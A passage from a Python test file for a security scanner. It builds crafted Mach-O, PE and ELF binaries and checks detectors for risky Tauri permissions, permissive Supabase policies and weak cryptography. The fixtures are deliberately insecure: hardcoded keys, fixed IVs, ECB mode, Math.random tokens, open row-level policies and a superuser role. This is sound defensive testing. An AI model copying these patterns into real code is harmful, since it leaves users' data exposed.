        out = [seg, struct.pack(o + "IIIIII", 0xC, 24 + len(lib), 24, 2, 0, 0) + lib]
        if cifrato is not None:
            out.append(struct.pack(o + "IIIII", 0x21, 20, 0, 0, cifrato))
        out.append(struct.pack(o + "IIIIII", 0x2, 24, off_sym, len(simboli), off_str, len(nomi)))
        if extra_cmd:
            out.append(extra_cmd)
        return b"".join(out), len(out)

    cmds, _ = comandi(0, 0, 0)
    off_sez = 28 + len(cmds)
    off_sym = off_sez + len(codice)
    simb, pos = b"", 1
    for s in simboli:
        tipo_n = 0x01 if s.startswith("_") else 0x0F  # esterno non definito / definito
        simb += struct.pack(o + "IBBhI", pos, tipo_n, 0, 1 << 8, 0)
        pos += len(s) + 1
    off_str = off_sym + len(simb)
    cmds, n = comandi(off_sez, off_sym, off_str)
    magia = 0xFEEDFACE
    testa = struct.pack(o + "IiiIIII", magia, 7, 3, tipo, n, len(cmds), flags)
    return testa + cmds + codice + simb + nomi


def test_macho_32_bit_cifrato_e_big_endian():
    for ordine in ("<", ">"):
        b = leggi(macho32(ordine=ordine, sezioni=2, cifrato=1, extra_cmd=struct.pack(ordine + "II", 0x26, 16)
                          + b"\0" * 8))
        assert (b.formato, b.bit, b.tipo, b.architetture, b.errore) == ("macho", 32, "eseguibile", ["i386"], "")
        assert b.cifrato and not b.firmato and [s.nome for s in b.sezioni] == ["__s0", "__s1"]
        assert b.sezioni[0].eseguibile and not b.sezioni[1].eseguibile
        assert b.importazioni == {"/usr/lib/libSystem.B.dylib": ["printf"]}
    assert leggi(macho32(cifrato=0)).cifrato is False
    assert leggi(macho32(tipo=1, flags=0)).protezioni == {"NX": True} and leggi(macho32(tipo=1)).tipo == "oggetto"


def test_macho_fat_a_64_bit_e_rovinati():
    fetta = macho32()
    testa = struct.pack(">II", 0xCAFEBABF, 1) + struct.pack(">iiQQII", 7, 3, 0x1000, len(fetta), 12, 0)
    dati = testa + b"\0" * (0x1000 - len(testa)) + fetta
    b = leggi(dati)
    assert (b.formato, b.bit, b.architetture, b.errore) == ("macho", 32, ["i386"], "")
    assert b.librerie == ["/usr/lib/libSystem.B.dylib"] and b.importazioni == {"/usr/lib/libSystem.B.dylib": ["printf"]}
    doppio = struct.pack(">II", 0xCAFEBABF, 2) + struct.pack(">iiQQII", 7, 3, 0x1000, len(fetta), 12, 0) \
        + struct.pack(">iiQQII", 7, 3, 0x2000, len(fetta), 12, 0)
    doppio += b"\0" * (0x1000 - len(doppio)) + fetta + b"\0" * (0x1000 - len(fetta)) + fetta
    unito = leggi(doppio)
    assert unito.architetture == ["i386", "i386"] and unito.librerie == ["/usr/lib/libSystem.B.dylib"]
    assert unito.importazioni == {"/usr/lib/libSystem.B.dylib": ["printf"]} and len(unito.sezioni) == 2
    fuori = struct.pack(">II", 0xCAFEBABE, 1) + struct.pack(">iiIII", 7, 3, 0x9000, 100, 12)
    assert leggi(fuori + b"\0" * 64).errore == "intestazioni non leggibili: architettura fuori dal file"
    assert _macho(struct.pack(">II", 0xCAFEBABE, 0)).errore == "Mach-O fat senza architetture"
    rotto = bytearray(macho32())
    struct.pack_into("<I", rotto, 28 + 4, 4)  # dimensione del primo comando sotto il minimo
    assert leggi(bytes(rotto)).errore == "intestazioni non leggibili: comando di caricamento rovinato"
    lib = bytearray(macho32())
    pos = 28 + 56 + 68
    struct.pack_into("<I", lib, pos + 8, 200)  # testo della libreria fuori dal comando
    assert leggi(bytes(lib)).errore == "intestazioni non leggibili: testo fuori dal comando"


def test_testi_utf16_e_firma_fuori_dal_file():
    from tcv.binari import _firma_con_certificato, testi
    assert list(testi(b"\0" + "ciao a tutti".encode("utf-16-le") + b"\0\0")) == ["ciao a tutti"]
    assert _firma_con_certificato(b"\0" * 8, 0) is False and _firma_con_certificato(b"\0" * 20, 4) is False
    blob = struct.pack(">III", 0xFADE0CC0, 20, 1) + struct.pack(">II", 0, 400)
    assert _firma_con_certificato(blob, 0) is False


def test_binari_scan_salta_file_grandi_e_non_programmi(tmp_path, monkeypatch):
    from tcv.tools import binari as t
    (tmp_path / "a.exe").write_bytes(pe32())
    (tmp_path / "b.dll").write_bytes(b"non un programma")
    (tmp_path / "grande.exe").write_bytes(pe32() + b"\0" * 64)
    (tmp_path / "app.vcxproj").write_text("<Project/>", encoding="utf-8")
    monkeypatch.setattr(t, "MAX_BYTES", len(pe32()) + 10)
    trovati, dettaglio = t.Binari().scan(None, build_context(tmp_path), Config(), tmp_path)
    assert dettaglio == "1 programma compilato letto"
    assert [(f.rule_id, f.path) for f in trovati] == [("binario-protezioni", "a.exe"), ("binario-non-firmato", "a.exe")]
    monkeypatch.setattr(t, "MAX_FILE", 0)
    assert t.Binari().scan(None, build_context(tmp_path), Config(), tmp_path)[1] == "0 programmi compilati letti"
    assert t._sorgente_accanto(build_context(tmp_path), "a.exe") == "il progetto Visual Studio"
    assert t.Binari().relevant(build_context(tmp_path)) is True


def test_binari_analizza_32_bit_e_dentro_un_archivio():
    from tcv.tools.binari import analizza
    trovati = analizza("x.exe", pe32(), dentro="Payload/x.exe")
    assert [(f.rule_id, f.severity) for f in trovati] == [("binario-protezioni", Severity.INFO),
                                                          ("binario-non-firmato", Severity.LOW)]
    assert trovati[0].message.startswith("programma PE a 32 bit (Payload/x.exe): protezioni spente: CFG")
    lib = analizza("lib.so", elf(interprete=False, nx=False))
    assert [(f.rule_id, f.severity) for f in lib] == [("binario-protezioni", Severity.MEDIUM)]
    assert lib[0].message.startswith("libreria ELF a 64 bit: protezioni spente: NX")
    solo_relro = analizza("lib.so", elf(interprete=False, relro=False))
    assert [(f.rule_id, f.severity) for f in solo_relro] == [("binario-protezioni", Severity.LOW)]


# ------------------------------------------------------------------- Tauri
def _tauri(conf, capability=None, cargo="", rust="", rel_cargo=None, rel="tauri.conf.json"):
    import json

    from tcv.tools.tauri import analizza
    testo = json.dumps(conf, indent=1)
    return [(f.rule_id, f.severity, f.line, f.path) for f in
            analizza(rel, testo, conf, capability, cargo, rust, rel_cargo)]


def test_tauri_v1_rami_dell_allowlist():
    conf = {"tauri": {"allowlist": {
        "fs": {"readFile": True, "scope": {"allow": ["/**", {"path": "C:/**"}, {"url": 3}, 5]}},
        "protocol": {"asset": True, "assetScope": ["$HOME/**", "$APPDATA/x"]},
        "shell": {"sidecar": True, "open": "file://.*",
                  "scope": [{"name": "py", "cmd": "C:\\Python\\python.exe", "args": [{"validator": "\\S+"}]},
                            {"name": "s", "cmd": "bin/x", "args": True, "sidecar": True}, "testo"]},
        "http": {"all": True, "scope": ["*://*", "https://api.x.com"]}},
        "security": {"csp": "", "dangerousDisableAssetCspModification": ["style-src"],
                     "dangerousRemoteUrlIpcAccess": [{"url": "https://x.com"}, "no"]},
        "windows": [{"url": "https://x.com"}]}}
    assert _tauri(conf) == [
        ("tauri-fs-scope", Severity.MEDIUM, 8, "tauri.conf.json"),
        ("tauri-fs-scope", Severity.MEDIUM, 10, "tauri.conf.json"),
        ("tauri-asset-scope", Severity.MEDIUM, 22, "tauri.conf.json"),
        ("tauri-shell", Severity.HIGH, 32, "tauri.conf.json"),
        ("tauri-shell-open", Severity.MEDIUM, 28, "tauri.conf.json"),
        ("tauri-http-scope", Severity.MEDIUM, 51, "tauri.conf.json"),
        ("tauri-remoto", Severity.MEDIUM, 61, "tauri.conf.json"),
        ("tauri-csp-modifica", Severity.LOW, 58, "tauri.conf.json"),
        ("tauri-csp", Severity.INFO, 57, "tauri.conf.json")]
    # allowlist "all": anche fs, protocollo, shell e http senza le singole voci; shell.open stretto e' valido
    tutto = {"tauri": {"allowlist": {"all": True, "fs": {"scope": ["**"]}, "protocol": {"assetScope": ["~/**"]},
                                     "shell": {"open": True, "scope": []}, "http": {"scope": ["https://*"]}},
                       "security": {"csp": None}}}
    assert [r for r, *_ in _tauri(tutto)] == ["tauri-allowlist-tutto", "tauri-fs-scope", "tauri-asset-scope",
                                              "tauri-http-scope", "tauri-csp"]
    assert _tauri(tutto)[1][1] == Severity.HIGH and _tauri(tutto)[-1][1] == Severity.MEDIUM
    spento = {"tauri": {"allowlist": {"fs": {"readFile": False, "scope": ["**"]}, "shell": {"execute": False},
                                      "protocol": {"asset": False, "assetScope": ["**"]}, "http": "x"},
                        "security": {"csp": "default-src 'self'"}}}
    assert _tauri(spento) == []
    assert [r for r, *_ in _tauri({"tauri": {"allowlist": {"protocol": {"all": True, "assetScope": ["/**"]},
                                                           "fs": "x", "shell": "x"}}})] == [
        "tauri-asset-scope", "tauri-csp"]


def test_tauri_v2_rami_delle_capability():
    cap = {"identifier": "c", "permissions": [
        "fs:allow-home-read", "fs:allow-home-write-recursive", 3, {"identifier": "fs:scope", "allow": ["/**"]},
        {"identifier": "shell:allow-spawn", "allow": [{"name": "n", "cmd": "node", "args": True},
                                                      {"name": "g", "cmd": "git", "args": ["x"]}]},
        {"identifier": "http:default", "allow": [{"url": "https://*"}, {"url": "https://a.b"}]},
        {"identifier": "core:x"}],
        "remote": {"urls": ["https://a.b", 4]}}
    conf = {"app": {"security": {"capabilities": [cap, "x"], "assetProtocol": {"enable": False, "scope": ["**"]},
                                 "dangerousDisableAssetCspModification": True}}}
    trovati = _tauri(conf, [("caps/x.json", "{}", {"permissions": "no", "remote": {"urls": ["https://*.x"]}})],
                     rust="WebviewUrl::External", cargo='[dependencies.tauri]\nversion="2"\nfeatures = ["devtools"]\n',
                     rel_cargo="Cargo.toml")
    assert trovati == [
        ("tauri-fs-scope", Severity.MEDIUM, 8, "tauri.conf.json"),
        ("tauri-fs-scope", Severity.HIGH, 9, "tauri.conf.json"),
        ("tauri-fs-scope", Severity.HIGH, 14, "tauri.conf.json"),
        ("tauri-shell", Severity.HIGH, 22, "tauri.conf.json"),
        ("tauri-http-scope", Severity.MEDIUM, 38, "tauri.conf.json"),
        ("tauri-remoto", Severity.HIGH, 50, "tauri.conf.json"),
        ("tauri-remoto", Severity.HIGH, None, "caps/x.json"),
        ("tauri-csp-modifica", Severity.MEDIUM, 64, "tauri.conf.json"),
        ("tauri-csp", Severity.INFO, None, "tauri.conf.json"),
        ("tauri-devtools", Severity.LOW, 1, "Cargo.toml")]
    assert _tauri({"app": {"windows": [], "security": {}}}, rust="WindowUrl::App WebviewUrl::External")[0][1] == \
        Severity.LOW
    assert _tauri({"app": {"windows": "x"}}, rust="WebviewUrl::External")[0][1] == Severity.INFO


def test_tauri_carica_e_scan_con_capability(tmp_path):
    from tcv.tools.tauri import Tauri, carica
    assert carica("Tauri.toml", "[app\n") is None and carica("tauri.conf.json", "[1, 2]") is None
    assert carica("tauri.conf.json", "{ // commento\n \"a\": 1 }") == {"a": 1}
    assert carica("tauri.conf.json", "non json") is None
    for rel, testo in {"app/tauri.conf.json": '{"app": {"security": {"csp": "x"}}}',
                       "app/tauri.windows.conf.json": '{"app": {"security": {"csp": "x"}}}',
                       "app/rotto.conf.json": "{",
                       "app/capabilities/a.json": '{"capabilities": [{"identifier": "a", "permissions": '
                                                  '["fs:allow-home-read"]}, 3]}',
                       "app/capabilities/b.toml": 'identifier = "b"\npermissions = ["fs:allow-home-read"]\n',
                       "app/capabilities/gen/c.json": '{"identifier": "c", "permissions": ["fs:allow-home-read"]}',
                       "app/capabilities/d.txt": "x", "app/capabilities/e.json": "[]",
                       "app/src/main.rs": "fn main() {}", "tauri.conf.json": "{non json"}.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(testo, encoding="utf-8")
    trovati, dettaglio = Tauri().scan(None, build_context(tmp_path), Config(), tmp_path)
    assert dettaglio == "3 configurazioni"
    assert [(f.rule_id, f.path, f.line) for f in trovati] == [
        ("tauri-fs-scope", "app/capabilities/a.json", 1), ("tauri-fs-scope", "app/capabilities/b.toml", 2)]


# ------------------------------------------------------------------- Supabase
def test_supabase_istruzioni_meno_comuni():
    from tcv.tools.supabase import SqlState, check_sql, finish_sql
    stato = SqlState()
    sql = textwrap.dedent("""
        create table public.a (id int);
        create table public.b (id int);
        create table public.c (id int);
        alter table public.a enable row level security;
        alter table public.a no force row level security;
        drop table if exists public.b, public.c cascade;
        alter default privileges in schema public grant all on tables to anon, authenticated;
        alter default privileges in schema public grant all on tables to service_role;
        create role pippo with superuser;
        alter role "x" bypassrls;
        create function public.f() returns void security definer as $$ select 1 $$ language sql;
        revoke execute on function public.f from anon;
        revoke execute on function public.g from postgres;
        insert into storage.buckets (id, name) values ('x', 'x');
        insert into storage.buckets (id, name, public) values ('pub', 'pub', true), ('priv', 'priv', false);
        insert into storage.buckets (name, public) values ('senza id', true);
        select 1;
    """)
    got = [(f.rule_id, f.line, f.severity) for f in check_sql("m.sql", sql, stato)]
    assert got == [("SB-DB-008", 8, Severity.LOW), ("SB-DB-009", 10, Severity.MEDIUM),
                   ("SB-DB-006", 12, Severity.MEDIUM),
                   ("SB-STO-001", 16, Severity.LOW), ("SB-STO-001", 17, Severity.LOW)]
    assert set(stato.tables) == {("public", "a")} and stato.tables[("public", "a")].rls is True
    assert stato.revoked == {"f"} and stato.definer == {"f": ("m.sql", 12)}
    assert finish_sql(stato) == []
    assert "Bucket pubblico 'pub'" in check_sql("m.sql", sql, SqlState())[-2].message
    assert "Bucket pubblico ?" in check_sql("m.sql", sql, SqlState())[-1].message


def test_supabase_policy_rami():
    from tcv.tools.supabase import SqlState, check_sql
    sql = textwrap.dedent("""
        create policy "su" on storage.objects for update to anon using (bucket_id = 'x') with check (true);
        create policy "leggi" on storage.objects for select to authenticated using (true);
        create policy "tutto" on storage.objects to public using (bucket_id = 'a');
        create policy "r" on storage.objects as restrictive for insert to anon with check (true);
        create policy "srv" on public.t for all to service_role using (true);
        create policy "ins" on public.t for insert to authenticated with check (true);
        create policy "del" on public.t for delete to authenticated using (auth.uid() is not null);
        create policy "upd" on public.t for update to authenticated using (auth.jwt() is not null);
        create policy "meta" on public.t for select to authenticated
          using (auth.jwt() -> 'user_metadata' ->> 'r' = 'a');
        create policy "sel" on public.t for select to anon using (owner = auth.uid());
        alter policy "sel" on public.t to authenticated using (true);
        alter policy "nuova" on public.t using (true);
    """)
    got = [(f.rule_id, f.line, f.severity, f.message.split('"')[1]) for f in check_sql("p.sql", sql, SqlState())]
    assert got == [("SB-STO-003", 2, Severity.HIGH, "su"), ("SB-STO-004", 3, Severity.LOW, "leggi"),
                   ("SB-DB-003", 7, Severity.MEDIUM, "ins"), ("SB-DB-003", 8, Severity.MEDIUM, "del"),
                   ("SB-DB-003", 9, Severity.MEDIUM, "upd"), ("SB-DB-004", 10, Severity.HIGH, "meta"),
                   ("SB-DB-003", 13, Severity.LOW, "sel"), ("SB-DB-003", 14, Severity.HIGH, "nuova")]


def test_supabase_scan_salta_lockfile_e_minificati(tmp_path):
    import json

    from tcv.tools.supabase import Supabase
    chiave = "sb_secret_" + "a" * 24
    for rel, testo in {"package.json": json.dumps({"dependencies": {"@supabase/supabase-js": "2"}}),
                       "supabase/config.toml": "[auth]\nenable_refresh_token_rotation = false\n",
                       "supabase/vuota.sql": "", "app.min.js": f"const k = '{chiave}';",
                       "yarn.lock": f"x {chiave}", ".env.local": f"K={chiave}\n", "nota.md": "niente qui",
                       "vite.config.ts": "export default {}", "web/app.ts": "const a = 1;\n"}.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(testo, encoding="utf-8")
    trovati, dettaglio = Supabase().scan(None, build_context(tmp_path), Config(), tmp_path)
    assert dettaglio.startswith("un file SQL")
    assert [(f.rule_id, f.path) for f in trovati] == [("SB-KEY-001", ".env.local"),
                                                     ("SB-AUTH-006", "supabase/config.toml")]


# ------------------------------------------------------------------- crittografia
def test_crittografia_python_rami_meno_comuni():
    from tcv.tools.crittografia import analizza_py
    codice = textwrap.dedent("""
        import hashlib, random
        from Crypto.Cipher import AES
        from cryptography.hazmat.primitives.ciphers import modes

        h = hashlib.new("sha256", password.encode())
        k = hashlib.new("md5")
        c = AES.new(key=b"0123456789abcdef", mode=AES.MODE_CBC, IV=b"x" * 16)
        m = modes.ECB()
        n = modes.CBC(b"\\0" * 16)

        class Generatore:
            token = random.random()

            def reset_code(self):
                try:
                    return random.randint(0, 9)
                except ValueError:
                    random.choice("ab")
                finally:
                    x = 1

        def nonce():
            random.shuffle(lista)
            if True:
                v: int = random.getrandbits(8)
            else:
                d["api_key"] = random.random()
    """)
    got = [(f.rule_id, f.line) for f in analizza_py("c.py", codice)]
    assert got == [("cripto-password-hash", 6), ("cripto-chiave-fissa", 8), ("cripto-iv-fisso", 8),
                   ("cripto-ecb", 9), ("cripto-iv-fisso", 10), ("cripto-random-segreto", 13),
                   ("cripto-random-segreto", 17), ("cripto-random-segreto", 19), ("cripto-random-segreto", 24),
                   ("cripto-random-segreto", 26), ("cripto-random-segreto", 28)]
    assert analizza_py("vuoto.py", "") == []


def test_crittografia_javascript_rami_meno_comuni():
    from tcv.tools.crittografia import analizza_js
    codice = textwrap.dedent("""
        const ALG = 'aes-128-ecb';
        const KEY = Buffer.from('chiave segreta');
        const IV = new Uint8Array(16);
        const ZERO = Buffer.alloc(16, 0);
        const c1 = crypto.createCipheriv(ALG, KEY, IV);
        const c2 = crypto.createCipheriv('aes-256-cbc', new TextEncoder().encode('k'), ZERO);
        const c3 = crypto.createCipheriv('aes-256-cbc', chiave, iv);
        const e = CryptoJS.AES.encrypt(msg, KEY, { iv: CryptoJS.enc.Hex.parse('00') });
        const f = CryptoJS.AES.decrypt(msg, chiave, { iv: ivCasuale });
        const g = CryptoJS.AES.encrypt(msg, k, { mode: CryptoJS.mode.ECB });
        const h = CryptoJS.SHA256(password + salt);
        const p = md5(hashedPassword);
        const w = sha1(userPassword);
        obj.resetToken = Math.random();
        const lista = [Math.random()];
        export const sessionId = Math.random().toString(36);
        function creaOtp() { return Math.floor(Math.random() * 1e6); }
        const pin = { pinCode: Math.random() };
    """)
    got = [(f.rule_id, f.line) for f in analizza_js("c.js", codice)]
    assert got == [("cripto-ecb", 6), ("cripto-chiave-fissa", 6), ("cripto-iv-fisso", 6),
                   ("cripto-chiave-fissa", 7), ("cripto-iv-fisso", 7), ("cripto-ecb", 11),
                   ("cripto-chiave-fissa", 9), ("cripto-iv-fisso", 9), ("cripto-password-hash", 12),
                   ("cripto-password-hash", 14), ("cripto-random-segreto", 15), ("cripto-random-segreto", 17),
                   ("cripto-random-segreto", 18), ("cripto-random-segreto", 19)]
